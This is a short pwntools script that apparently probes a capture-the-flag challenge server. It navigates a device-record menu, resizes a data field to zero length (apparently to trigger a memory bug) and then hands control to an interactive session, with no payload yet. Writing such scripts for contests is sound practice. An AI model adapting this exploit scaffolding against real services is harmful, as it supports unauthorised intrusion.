#!/usr/bin/env python3
from pwn import *

HOST = "tcp.sasc.tf"
PORT = 6767

context.log_level = "debug"

SN = b"SHCTDDJ0000001"


def recv_some(io, timeout=2):
    data = io.recv(timeout=timeout)
    if data:
        print(data.decode(errors="replace"))
    return data


def main():
    io = remote(HOST, PORT)

    # ---------------------------------------------------------
    # Initial menu
    # ---------------------------------------------------------

    log.info("Waiting for initial menu...")
    recv_some(io, 3)

    # ---------------------------------------------------------
    # Add TDDJ
    # ---------------------------------------------------------

    log.info("Sending option 3")
    io.sendline(b"3")

    recv_some(io, 2)

    log.info("Sending TDDJ serial")
    io.sendline(SN)

    recv_some(io, 2)

    # ---------------------------------------------------------
    # Edit TDDJ
    # ---------------------------------------------------------

    log.info("Sending option 4")
    io.sendline(b"4")

    recv_some(io, 2)

    log.info("Sending TDDJ serial")
    io.sendline(SN)

    recv_some(io, 2)

    # ---------------------------------------------------------
    # Select dat
    # ---------------------------------------------------------

    log.info("Selecting dat")
    io.sendline(b"dat")

    recv_some(io, 2)

    # ---------------------------------------------------------
    # Resize
    # ---------------------------------------------------------

    log.info("Sending new data length = 0")
    io.sendline(b"0")

    recv_some(io, 3)

    # ---------------------------------------------------------
    # DON'T automatically issue another menu command yet.
    #
    # Dump the complete current state first.
    # ---------------------------------------------------------

    log.info("Current remote state:")

    recv_some(io, 3)

    # ---------------------------------------------------------
    # Hand control to user.
    # ---------------------------------------------------------

    log.info("Entering raw interactive mode")
    io.interactive()


if __name__ == "__main__":
    main()
